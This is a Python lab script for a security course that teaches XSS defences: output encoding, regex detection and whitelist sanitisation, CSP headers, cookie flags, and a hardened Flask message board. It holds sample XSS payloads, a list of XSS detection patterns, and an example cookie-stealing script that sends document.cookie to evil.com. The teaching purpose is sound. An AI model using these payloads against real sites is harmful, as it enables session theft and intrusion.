#!/usr/bin/env python3
"""
============================================================================
MODULE 5, LAB 19: XSS Defense & Prevention — Hands-On
============================================================================

🎯 OBJECTIVE: Build real XSS defenses that students can test against
              the attack payloads from Module 4's 15_xss_attack.py.

💡 WHY THIS MATTERS:
   - A pentester's report is useless without REMEDIATION advice
   - AppSec engineers implement these defenses daily
   - Understanding defense makes you a better attacker (you know what to bypass)

📋 WHAT THIS SCRIPT COVERS:
   1. HTML Output Encoding — the #1 defense
   2. Input Sanitization — whitelist and blacklist approaches
   3. Content Security Policy (CSP) — browser-level protection
   4. Cookie Hardening — prevent cookie theft even if XSS exists
   5. A SECURE message board that blocks every payload from the attack lab
   6. Side-by-side comparison: vulnerable vs. secure code

📝 SETUP:
   pip3 install flask bleach       # bleach is an HTML sanitization library

📝 USAGE:
   python3 19_xss_defense.py                  # Run all demos
   python3 19_xss_defense.py --serve          # Start secure demo server on port 5002

============================================================================
"""

import re
import html
import sqlite3
import os
import sys
import json
from datetime import datetime

# Try to import optional dependencies
try:
    import bleach
    HAS_BLEACH = True
except ImportError:
    HAS_BLEACH = False
    print("[!] 'bleach' not installed. Run: pip3 install bleach")
    print("    Some demos will use html.escape() as fallback.\n")

try:
    from flask import Flask, request, render_template_string, session, redirect, g
    HAS_FLASK = True
except ImportError:
    HAS_FLASK = False
    print("[!] 'flask' not installed. Run: pip3 install flask")
    print("    The live server demo will be skipped.\n")


# ============================================================================
# SECTION 1: OUTPUT ENCODING (The #1 Most Important Defense)
# ============================================================================

class OutputEncoder:
    """
    Demonstrates output encoding — converting dangerous characters to safe ones.
    
    🔍 KEY CONCEPT:
       Output encoding does NOT remove or block input.
       It TRANSFORMS characters so they display as TEXT instead of CODE.
       
       < becomes &lt;    (browser shows "<" but doesn't parse it as HTML)
       > becomes &gt;
       " becomes &quot;
       ' becomes &#x27;
       & becomes &amp;
       
    💡 WHY THIS IS THE #1 DEFENSE:
       - Works even if you forget input validation
       - Doesn't break legitimate input (users CAN type < and >)
       - The browser safely displays the characters without executing them
    """

    @staticmethod
    def encode_html(user_input):
        """
        HTML-encode all special characters.
        
        This is what Jinja2 does AUTOMATICALLY with {{ variable }}
        (but NOT with {{ variable | safe }}, which is why the vuln app is broken)
        """
        # Python's html.escape() handles the core dangerous characters
        encoded = html.escape(user_input, quote=True)
        return encoded

    @staticmethod
    def demo():
        """Run encoding demonstrations with real XSS payloads."""
        print(f"\n{'═' * 60}")
        print(f"  🔒 DEMO 1: Output Encoding")
        print(f"{'═' * 60}")
        
        # These are the SAME payloads from the attack script
        test_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert(1)>",
            '<a href="javascript:alert(1)">Click</a>',
            "<svg onload=alert('XSS')>",
            '"><script>alert(1)</script><input value="',
            "<script>document.cookie</script>",
        ]
        
        print("\n  ┌─────────────────────────────────────────────────────────┐")
        print("  │ BEFORE (Dangerous)      →  AFTER (Safe / Encoded)       │")
        print("  └─────────────────────────────────────────────────────────┘")
        
        for payload in test_payloads:
            encoded = OutputEncoder.encode_html(payload)
            # Show first 35 chars of each for readability
            display_payload = payload[:45] + ('...' if len(payload) > 45 else '')
            display_encoded = encoded[:45] + ('...' if len(encoded) > 45 else '')
            print(f"\n  DANGEROUS: {display_payload}")
            print(f"  ENCODED:   {display_encoded}")
            print(f"  SAFE? → The browser will show this as TEXT, not execute it ✅")
        
        print(f"\n  💡 KEY TAKEAWAY:")
        print(f"     html.escape() turns <script> into &lt;script&gt;")
        print(f"     The browser renders it as the TEXT '<script>' — not as code!")
        print(f"     This is EXACTLY what Jinja2's {{ '{{' }} variable {{ '}}' }} does automatically.")
        print(f"     The vulnerable app used {{ '{{' }} variable | safe {{ '}}' }} which DISABLES this!")


# ============================================================================
# SECTION 2: INPUT SANITIZATION
# ============================================================================

class InputSanitizer:
    """
    Input sanitization — cleaning user input before storing it.
    
    🔍 TWO APPROACHES:
    
    BLACKLIST (Block Known Bad):
       - Block <script>, onerror, javascript:, etc.
       - WEAK: Attackers find new bypasses constantly
       - Easy to implement but easy to bypass
    
    WHITELIST (Allow Known Good):
       - Only allow specific characters/patterns
       - STRONG: If it's not explicitly allowed, it's blocked
       - Harder to implement but much more secure
    
    💡 BEST PRACTICE:
       Use BOTH:
       1. Whitelist validation on INPUT (reject bad data)
       2. Output encoding on OUTPUT (encode anything that slipped through)
       This is called "defense in depth"
    """

    # ── Dangerous patterns that indicate XSS attempts ──
    XSS_PATTERNS = [
        # Script tags (various cases and encodings)
        r'<\s*script',
        r'</\s*script',
        # Event handlers (onerror, onload, onclick, etc.)
        r'\bon\w+\s*=',
        # JavaScript protocol
        r'javascript\s*:',
        # Data URI with script
        r'data\s*:\s*text/html',
        # Expression/eval
        r'expression\s*\(',
        r'eval\s*\(',
        # document object access
        r'document\s*\.',
        r'window\s*\.',
        # Common XSS functions
        r'alert\s*\(',
        r'confirm\s*\(',
        r'prompt\s*\(',
        r'String\.fromCharCode',
        # HTML entities that could be part of encoded attacks
        r'&#[xX]?[0-9a-fA-F]+;',
        # SVG with handlers
        r'<\s*svg[^>]*on\w+',
        # Iframe injection
        r'<\s*iframe',
        # Object/embed tags
        r'<\s*object',
        r'<\s*embed',
    ]

    @classmethod
    def detect_xss(cls, user_input):
        """
        Detect XSS attempts in user input.
        
        Returns: (is_safe, matched_patterns)
        
        🔍 PENTEST NOTE:
           When testing a WAF, try to find patterns NOT in this list.
           Every blacklist has gaps!
        """
        matched = []
        input_lower = user_input.lower()
        
        for pattern in cls.XSS_PATTERNS:
            if re.search(pattern, input_lower, re.IGNORECASE):
                matched.append(pattern)
        
        return (len(matched) == 0, matched)

    @classmethod
    def sanitize_whitelist(cls, user_input, allowed_chars=None):
        """
        WHITELIST approach — only keep allowed characters.
        
        This is the STRONGEST form of input validation.
        If a character isn't in our allowed list, it's removed.
        """
        if allowed_chars is None:
            # Default: letters, numbers, basic punctuation, spaces
            allowed_chars = set(
                'abcdefghijklmnopqrstuvwxyz'
                'ABCDEFGHIJKLMNOPQRSTUVWXYZ'
                '0123456789'
                ' .,!?@#-_()/'
            )
        
        sanitized = ''.join(c for c in user_input if c in allowed_chars)
        return sanitized

    @classmethod
    def sanitize_with_bleach(cls, user_input, allow_tags=None):
        """
        Use the 'bleach' library for HTML sanitization.
        
        Bleach is specifically designed for this — it's battle-tested
        and handles edge cases that regex-based filters miss.
        
        💡 USE CASE: When you NEED to allow some HTML (rich text editor,
           markdown rendering, etc.) but want to block dangerous tags.
        """
        if not HAS_BLEACH:
            # Fallback: strip ALL HTML
            return html.escape(user_input)
        
        if allow_tags is None:
            allow_tags = ['b', 'i', 'u', 'p', 'br', 'a', 'ul', 'ol', 'li']
        
        clean = bleach.clean(
            user_input,
            tags=allow_tags,
            attributes={'a': ['href']},    # Only allow href on <a> tags
            protocols=['http', 'https'],    # Block javascript: protocol
            strip=True                      # Remove disallowed tags entirely
        )
        return clean

    @classmethod
    def demo(cls):
        """Run sanitization demonstrations with attack payloads."""
        print(f"\n{'═' * 60}")
        print(f"  🧹 DEMO 2: Input Sanitization")
        print(f"{'═' * 60}")
        
        test_cases = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert(1)>",
            '<a href="javascript:alert(1)">Click Me</a>',
            "Hello <b>World</b>!",                          # Legitimate HTML
            "I scored 5 > 3 in the test!",                  # Legitimate use of >
            "Normal message with no attacks.",               # Clean input
            '<svg onload=alert("XSS")>',
            "<<script>alert('XSS')//<</script>",
            "<ScRiPt>alert(1)</ScRiPt>",                    # Case bypass attempt
        ]
        
        print("\n  ── Blacklist Detection ──")
        print(f"  {'Input':<45} {'Safe?':<8} {'Matched Patterns'}")
        print(f"  {'─' * 90}")
        
        for tc in test_cases:
            is_safe, matched = cls.detect_xss(tc)
            display = tc[:42] + ('...' if len(tc) > 42 else '')
            status = "✅ Safe" if is_safe else "🚨 XSS!"
            patterns = ', '.join(matched[:2]) if matched else 'none'
            print(f"  {display:<45} {status:<8} {patterns}")
        
        print("\n  ── Whitelist Sanitization ──")
        print(f"  {'Input':<45} {'After Whitelist'}")
        print(f"  {'─' * 90}")
        
        for tc in test_cases:
            sanitized = cls.sanitize_whitelist(tc)
            display_in = tc[:42] + ('...' if len(tc) > 42 else '')
            display_out = sanitized[:42] + ('...' if len(sanitized) > 42 else '')
            print(f"  {display_in:<45} {display_out}")
        
        if HAS_BLEACH:
            print("\n  ── Bleach Library Sanitization ──")
            print(f"  {'Input':<45} {'After Bleach'}")
            print(f"  {'─' * 90}")
            
            for tc in test_cases:
                bleached = cls.sanitize_with_bleach(tc)
                display_in = tc[:42] + ('...' if len(tc) > 42 else '')
                display_out = bleached[:42] + ('...' if len(bleached) > 42 else '')
                print(f"  {display_in:<45} {display_out}")
        
        print(f"\n  💡 KEY TAKEAWAY:")
        print(f"     Whitelist: Removes ALL characters not explicitly allowed (strongest)")
        print(f"     Blacklist: Blocks known-bad patterns (can be bypassed)")
        print(f"     Bleach: Smart HTML sanitizer — allows safe tags, strips dangerous ones")
        print(f"     BEST: Combine input validation + output encoding (defense in depth)")


# ============================================================================
# SECTION 3: CONTENT SECURITY POLICY (CSP) BUILDER
# ============================================================================

class CSPBuilder:
    """
    Content Security Policy — a browser-level defense against XSS.
    
    🔍 HOW CSP WORKS:
       The server sends an HTTP header that tells the browser:
       "Only execute scripts from THESE sources, block everything else."
       
       Even if an attacker injects a <script> tag via XSS,
       the browser REFUSES to execute it because it doesn't match the CSP.
    
    💡 CSP is your LAST LINE OF DEFENSE — if encoding and sanitization fail,
       CSP can still prevent the attack from executing.
    """

    def __init__(self):
        self.directives = {
            'default-src': ["'self'"],
            'script-src':  ["'self'"],
            'style-src':   ["'self'"],
            'img-src':     ["'self'"],
            'font-src':    ["'self'"],
            'connect-src': ["'self'"],
            'frame-src':   ["'none'"],
            'object-src':  ["'none'"],
            'base-uri':    ["'self'"],
            'form-action': ["'self'"],
        }
    
    def allow_inline_styles(self):
        """Allow inline styles (needed for many apps)."""
        if "'unsafe-inline'" not in self.directives['style-src']:
            self.directives['style-src'].append("'unsafe-inline'")
        return self
    
    def allow_cdn(self, cdn_domain):
        """Allow loading resources from a CDN."""
        for directive in ['script-src', 'style-src', 'font-src', 'img-src']:
            if cdn_domain not in self.directives[directive]:
                self.directives[directive].append(cdn_domain)
        return self
    
    def allow_images_from(self, source):
        """Allow images from a specific source."""
        if source not in self.directives['img-src']:
            self.directives['img-src'].append(source)
        return self
    
    def build(self):
        """Build the CSP header string."""
        parts = []
        for directive, sources in self.directives.items():
            parts.append(f"{directive} {' '.join(sources)}")
        return '; '.join(parts)
    
    @staticmethod
    def demo():
        """Demonstrate CSP configurations."""
        print(f"\n{'═' * 60}")
        print(f"  🛡️ DEMO 3: Content Security Policy (CSP)")
        print(f"{'═' * 60}")
        
        # Example 1: Strict CSP
        strict = CSPBuilder()
        print(f"\n  ── Strict CSP (Maximum Security) ──")
        print(f"  {strict.build()}")
        print(f"\n  What this blocks:")
        print(f"    ❌ <script>alert(1)</script>          — inline script blocked")
        print(f"    ❌ <img src=x onerror=alert(1)>       — inline event handler blocked")
        print(f"    ❌ javascript:alert(1)                 — javascript: protocol blocked")
        print(f"    ❌ <script src='http://evil.com/x.js'> — external script blocked")
        
        # Example 2: CSP with CDN
        cdn_csp = CSPBuilder()
        cdn_csp.allow_cdn("https://cdn.jsdelivr.net")
        cdn_csp.allow_inline_styles()
        print(f"\n  ── CSP with CDN (Typical Production) ──")
        print(f"  {cdn_csp.build()}")
        
        # Example 3: Show how to add CSP in Flask
        print(f"\n  ── How to Add CSP in Flask ──")
        print(f"""
    # Method 1: After-request hook (applies to ALL responses)
    @app.after_request
    def add_security_headers(response):
        response.headers['Content-Security-Policy'] = (
            "default-src 'self'; "
            "script-src 'self'; "
            "style-src 'self' 'unsafe-inline'; "
            "img-src 'self' data:; "
            "frame-src 'none'; "
            "object-src 'none'"
        )
        response.headers['X-Content-Type-Options'] = 'nosniff'
        response.headers['X-Frame-Options'] = 'DENY'
        response.headers['X-XSS-Protection'] = '1; mode=block'
        return response
        """)
        
        print(f"  💡 KEY TAKEAWAY:")
        print(f"     CSP is the SAFETY NET. Even if XSS gets injected,")
        print(f"     the browser refuses to execute unauthorized scripts.")
        print(f"     Always use CSP + output encoding + input validation together.")


# ============================================================================
# SECTION 4: COOKIE HARDENING
# ============================================================================

class CookieHardening:
    """
    Demonstrate how cookie flags prevent session theft via XSS.
    
    🔍 Even if XSS exists, proper cookie flags make theft IMPOSSIBLE:
       - HttpOnly: JavaScript CANNOT read the cookie
       - Secure: Cookie only sent over HTTPS
       - SameSite: Cookie not sent in cross-site requests
    """

    @staticmethod
    def demo():
        print(f"\n{'═' * 60}")
        print(f"  🍪 DEMO 4: Cookie Hardening")
        print(f"{'═' * 60}")
        
        print("""
  ┌─────────────────────────────────────────────────────────────┐
  │ FLAG        │ WHAT IT DOES                │ BLOCKS          │
  ├─────────────────────────────────────────────────────────────┤
  │ HttpOnly    │ JS cannot read cookie       │ Cookie theft    │
  │             │ (document.cookie = empty)    │ via XSS         │
  │ Secure      │ Only sent over HTTPS         │ Sniffing over   │
  │             │                              │ plain HTTP      │
  │ SameSite    │ Not sent in cross-origin     │ CSRF attacks    │
  │             │ requests                     │                 │
  └─────────────────────────────────────────────────────────────┘

  VULNERABLE Flask Configuration:
  ──────────────────────────────
    app.secret_key = "super_secret_key_123"   # Hardcoded!
    # No cookie flags set — all defaults are INSECURE
    
  SECURE Flask Configuration:
  ──────────────────────────────
    import secrets
    app.secret_key = secrets.token_hex(32)              # Random!
    app.config['SESSION_COOKIE_HTTPONLY'] = True         # JS can't read
    app.config['SESSION_COOKIE_SECURE'] = True           # HTTPS only
    app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'       # Block cross-site
    app.config['PERMANENT_SESSION_LIFETIME'] = 3600      # 1 hour expiry

  THE ATTACK SCENARIO:
  ──────────────────────────────
    WITHOUT HttpOnly:
      Attacker injects: <script>new Image().src='http://evil.com/'+document.cookie</script>
      → document.cookie returns "session=abc123xyz"
      → Attacker steals the session! 💀

    WITH HttpOnly:
      Attacker injects the SAME payload...
      → document.cookie returns "" (empty string!)
      → Cookie is INVISIBLE to JavaScript
      → Attack FAILS! 🛡️

  💡 HttpOnly doesn't prevent XSS — the script still runs.
     But it prevents the MOST DAMAGING outcome: session theft.
        """)


# ============================================================================
# SECTION 5: SECURE MESSAGE BOARD (Live Demo Server)
# ============================================================================

SECURE_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Secure Message Board</title>
    <style>
        body { font-family: 'Segoe UI', Arial, sans-serif; margin: 0; padding: 0;
               background: #0a0a1a; color: #e0e0e0; }
        .container { max-width: 900px; margin: 0 auto; padding: 20px; }
        .header { background: linear-gradient(135deg, #1a3a1e, #1b4e2d);
                  padding: 20px; text-align: center; border-bottom: 2px solid #3fa06c; }
        .header h1 { color: #78fab8; margin: 0; }
        .card { background: #1a2e1a; border-radius: 8px; padding: 20px;
                margin: 20px 0; border: 1px solid #2d502d; }
        input[type="text"], textarea {
            width: 100%%; padding: 10px; margin: 8px 0; box-sizing: border-box;
            background: #0d200d; border: 1px solid #3d603d; border-radius: 4px;
            color: #e0e0e0; font-size: 14px; }
        button { background: #3fa06c; color: white; padding: 10px 20px;
                 border: none; border-radius: 4px; cursor: pointer; font-size: 14px; }
        button:hover { background: #5ec08b; }
        .safe { color: #69db7c; background: #1a2a1a; padding: 10px;
                border-radius: 4px; border-left: 4px solid #69db7c; margin: 10px 0; }
        .blocked { color: #ff6b6b; background: #2a1a1a; padding: 10px;
                   border-radius: 4px; border-left: 4px solid #ff6b6b; margin: 10px 0; }
        table { width: 100%%; border-collapse: collapse; margin: 15px 0; }
        th, td { padding: 10px; text-align: left; border-bottom: 1px solid #2d502d; }
        th { background: #162e16; color: #78fab8; }
        code { background: #0d200d; padding: 2px 6px; border-radius: 3px; color: #ffd43b; }
        .badge { padding: 2px 8px; border-radius: 10px; font-size: 11px; color: white; }
        .badge-safe { background: #2f9e44; }
        .badge-blocked { background: #e03131; }
    </style>
</head>
<body>
<div class="header">
    <h1>🛡️ Secure Message Board</h1>
    <p style="color:#aaa;">All 5 XSS defenses active — Try to bypass them!</p>
</div>
<div class="container">
    <div class="card">
        <h2>Defense Layers Active</h2>
        <div class="safe">✅ Layer 1: Input validation (blacklist + whitelist)</div>
        <div class="safe">✅ Layer 2: HTML output encoding (html.escape)</div>
        <div class="safe">✅ Layer 3: Content Security Policy header</div>
        <div class="safe">✅ Layer 4: HttpOnly + SameSite cookies</div>
        <div class="safe">✅ Layer 5: X-XSS-Protection header</div>
    </div>
    <div class="card">
        <h2>Post a Message</h2>
        <p>Try posting XSS payloads — they will all be neutralized!</p>
        %(alert)s
        <form method="POST">
            <label>Name:</label>
            <input type="text" name="name" placeholder="Your name" maxlength="50">
            <label>Message:</label>
            <textarea name="message" rows="4" placeholder="Type your message (try XSS payloads!)" maxlength="500"></textarea>
            <br><br>
            <button type="submit">Post Message</button>
        </form>
    </div>
    <div class="card">
        <h2>Messages</h2>
        <table>
            <tr><th>Name</th><th>Message</th><th>Status</th><th>Time</th></tr>
            %(messages)s
        </table>
    </div>
</div>
</body>
</html>
"""


def start_secure_server():
    """
    Start a SECURE message board that demonstrates all XSS defenses.
    
    Students can try every payload from the attack script and see them
    all get blocked/neutralized.
    """
    if not HAS_FLASK:
        print("  [!] Flask is required. Install with: pip3 install flask")
        return
    
    import secrets as sec
    
    app = Flask(__name__)
    app.secret_key = sec.token_hex(32)
    
    # ✅ Secure cookie configuration
    app.config['SESSION_COOKIE_HTTPONLY'] = True
    app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'
    
    DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "secure_messages.db")
    
    def init_db():
        conn = sqlite3.connect(DB_PATH)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS messages (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL,
                message TEXT NOT NULL,
                original_input TEXT,
                was_sanitized INTEGER DEFAULT 0,
                posted_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.commit()
        conn.close()
    
    init_db()
    
    # ✅ CSP and security headers on every response
    @app.after_request
    def add_security_headers(response):
        response.headers['Content-Security-Policy'] = (
            "default-src 'self'; "
            "script-src 'none'; "                    # Block ALL scripts!
            "style-src 'self' 'unsafe-inline'; "     # Allow inline styles
            "img-src 'self' data:; "
            "frame-src 'none'; "
            "object-src 'none'; "
            "base-uri 'self'"
        )
        response.headers['X-Content-Type-Options'] = 'nosniff'
        response.headers['X-Frame-Options'] = 'DENY'
        response.headers['X-XSS-Protection'] = '1; mode=block'
        response.headers['Referrer-Policy'] = 'strict-origin-when-cross-origin'
        return response
    
    @app.route("/", methods=["GET", "POST"])
    def message_board():
        alert_html = ""
        
        if request.method == "POST":
            name = request.form.get("name", "")
            message = request.form.get("message", "")
            
            # Save original for comparison
            original_name = name
            original_message = message
            
            # ✅ DEFENSE 1: Input validation
            is_name_safe, name_matches = InputSanitizer.detect_xss(name)
            is_msg_safe, msg_matches = InputSanitizer.detect_xss(message)
            
            was_sanitized = 0
            
            if not is_name_safe or not is_msg_safe:
                was_sanitized = 1
                all_matches = name_matches + msg_matches
                alert_html = (
                    '<div class="blocked">🚨 XSS attempt DETECTED and BLOCKED!<br>'
                    f'Matched patterns: {html.escape(", ".join(all_matches[:3]))}<br>'
                    'Your input was sanitized before storage.</div>'
                )
            
            # ✅ DEFENSE 2: Sanitize with whitelist
            name = InputSanitizer.sanitize_whitelist(name)
            message = InputSanitizer.sanitize_whitelist(
                message,
                allowed_chars=set(
                    'abcdefghijklmnopqrstuvwxyz'
                    'ABCDEFGHIJKLMNOPQRSTUVWXYZ'
                    '0123456789'
                    ' .,!?@#-_()/:;\'"&+=%\n'
                )
            )
            
            # Limit lengths
            name = name[:50]
            message = message[:500]
            
            if name and message:
                conn = sqlite3.connect(DB_PATH)
                # ✅ DEFENSE 3: Parameterized query (prevents SQLi too)
                conn.execute(
                    "INSERT INTO messages (name, message, original_input, was_sanitized) "
                    "VALUES (?, ?, ?, ?)",
                    (name, message, json.dumps({"name": original_name, "message": original_message}),
                     was_sanitized)
                )
                conn.commit()
                conn.close()
                
                if not was_sanitized:
                    alert_html = '<div class="safe">✅ Message posted safely!</div>'
        
        # Load messages
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT name, message, was_sanitized, posted_at FROM messages "
            "ORDER BY posted_at DESC LIMIT 20"
        ).fetchall()
        conn.close()
        
        messages_html = ""
        for name, message, sanitized, posted_at in rows:
            # ✅ DEFENSE 4: Output encoding when displaying
            safe_name = html.escape(str(name))
            safe_message = html.escape(str(message))
            badge = ('<span class="badge badge-blocked">sanitized</span>'
                     if sanitized else
                     '<span class="badge badge-safe">clean</span>')
            messages_html += (
                f"<tr><td>{safe_name}</td><td>{safe_message}</td>"
                f"<td>{badge}</td><td>{posted_at}</td></tr>\n"
            )
        
        if not messages_html:
            messages_html = '<tr><td colspan="4" style="text-align:center;color:#888;">No messages yet. Try posting one — or try an XSS payload!</td></tr>'
        
        page = SECURE_PAGE % {"messages": messages_html, "alert": alert_html}
        return page
    
    print("=" * 60)
    print("  🛡️  Secure Message Board")
    print("  All XSS defenses are ACTIVE!")
    print("=" * 60)
    print()
    print("  Open: http://127.0.0.1:5002")
    print()
    print("  Challenge: Try EVERY payload from 15_xss_attack.py")
    print("  Can you bypass all 5 defense layers?")
    print("=" * 60)
    
    app.run(debug=False, host="127.0.0.1", port=5002)


# ============================================================================
# SECTION 6: SIDE-BY-SIDE COMPARISON
# ============================================================================

def show_comparison():
    """Show vulnerable vs secure code side by side."""
    print(f"\n{'═' * 60}")
    print(f"  📝 DEMO 5: Vulnerable vs Secure Code")
    print(f"{'═' * 60}")
    
    comparisons = [
        {
            "title": "Rendering User Input in Templates",
            "vulnerable": '{{ message.body | safe }}',
            "why_bad": "| safe tells Jinja2 to render HTML as-is — including <script> tags!",
            "secure": '{{ message.body }}',
            "why_good": "Jinja2 auto-escapes by default: < becomes &lt;, > becomes &gt;",
        },
        {
            "title": "Storing User Input",
            "vulnerable": """body = request.form.get('body', '')
db.execute("INSERT INTO messages (body) VALUES (?)", (body,))
# Stored as-is — <script> tags preserved in DB""",
            "why_bad": "No validation or sanitization before storage",
            "secure": """body = request.form.get('body', '')
# Step 1: Validate
is_safe, patterns = InputSanitizer.detect_xss(body)
if not is_safe:
    return "Invalid input detected", 400
# Step 2: Sanitize
body = html.escape(body)
# Step 3: Store (parameterized query)
db.execute("INSERT INTO messages (body) VALUES (?)", (body,))""",
            "why_good": "Validate → Sanitize → Store. Defense in depth.",
        },
        {
            "title": "Setting Security Headers",
            "vulnerable": "# No security headers set at all",
            "why_bad": "Browser uses defaults — no XSS protection, allows framing, etc.",
            "secure": """@app.after_request
def add_headers(response):
    response.headers['Content-Security-Policy'] = "script-src 'self'"
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'DENY'
    return response""",
            "why_good": "CSP blocks inline scripts. X-Frame-Options prevents clickjacking.",
        },
        {
            "title": "Cookie Configuration",
            "vulnerable": """app.secret_key = "super_secret_key_123"
# Defaults: HttpOnly=False, Secure=False, SameSite=None""",
            "why_bad": "document.cookie can read session. Sent over HTTP. Sent cross-site.",
            "secure": """app.secret_key = secrets.token_hex(32)
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['SESSION_COOKIE_SECURE'] = True
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'""",
            "why_good": "JS can't read cookie. HTTPS only. No cross-site leakage.",
        },
    ]
    
    for i, comp in enumerate(comparisons, 1):
        print(f"\n  {'─' * 56}")
        print(f"  [{i}] {comp['title']}")
        print(f"  {'─' * 56}")
        print(f"\n  ❌ VULNERABLE:")
        for line in comp['vulnerable'].split('\n'):
            print(f"     {line}")
        print(f"     Why bad: {comp['why_bad']}")
        print(f"\n  ✅ SECURE:")
        for line in comp['secure'].split('\n'):
            print(f"     {line}")
        print(f"     Why good: {comp['why_good']}")


# ============================================================================
# MAIN
# ============================================================================

def main():
    print("=" * 70)
    print("  🛡️ XSS Defense & Prevention Lab")
    print("  Module 5: Defense & Secure Coding")
    print("=" * 70)
    
    if len(sys.argv) > 1 and sys.argv[1] == "--serve":
        start_secure_server()
        return
    
    # Run all demos
    OutputEncoder.demo()
    InputSanitizer.demo()
    CSPBuilder.demo()
    CookieHardening.demo()
    show_comparison()
    
    print(f"\n{'═' * 60}")
    print(f"  🎓 STUDENT EXERCISES")
    print(f"{'═' * 60}")
    print("""
    ✏️  Exercise 1 — Test the Secure Server
        Run:  python3 19_xss_defense.py --serve
        Open: http://127.0.0.1:5002
        Try every XSS payload from 15_xss_attack.py.
        Can any of them execute? Why or why not?

    ✏️  Exercise 2 — Inspect HTTP Headers
        Open Firefox → F12 → Network tab
        Visit http://127.0.0.1:5002
        Click on the request → Headers tab
        Find the Content-Security-Policy header.
        What does "script-src 'none'" mean?

    ✏️  Exercise 3 — Build Your Own Sanitizer
        Write a function that:
        a) Accepts user input
        b) Uses regex to detect XSS patterns
        c) Uses html.escape() to encode output
        d) Returns both: (is_safe: bool, cleaned_output: str)
        Test it with the payloads from the attack lab.

    ✏️  Exercise 4 — CSP Bypass Research
        Research CSP bypass techniques:
        a) What is a CSP nonce? How does it work?
        b) Can JSONP endpoints be used to bypass CSP?
        c) What happens with 'unsafe-inline' in script-src?
        d) How do attackers use base tag injection with CSP?

    ✏️  Exercise 5 — Compare the Three Apps
        Open three terminals:
        1. python3 08_vulnerable_app.py   → port 5000 (Module 3)
        2. python3 15_secure_app.py       → port 5001 (Module 5)
        3. python3 19_xss_defense.py --serve → port 5002 (This script)
        Try the SAME XSS payload on all three. Document the results.
    """)
    
    print(f"\n  To start the secure demo server:")
    print(f"    python3 19_xss_defense.py --serve")
    print(f"    Then open http://127.0.0.1:5002")


if __name__ == "__main__":
    main()
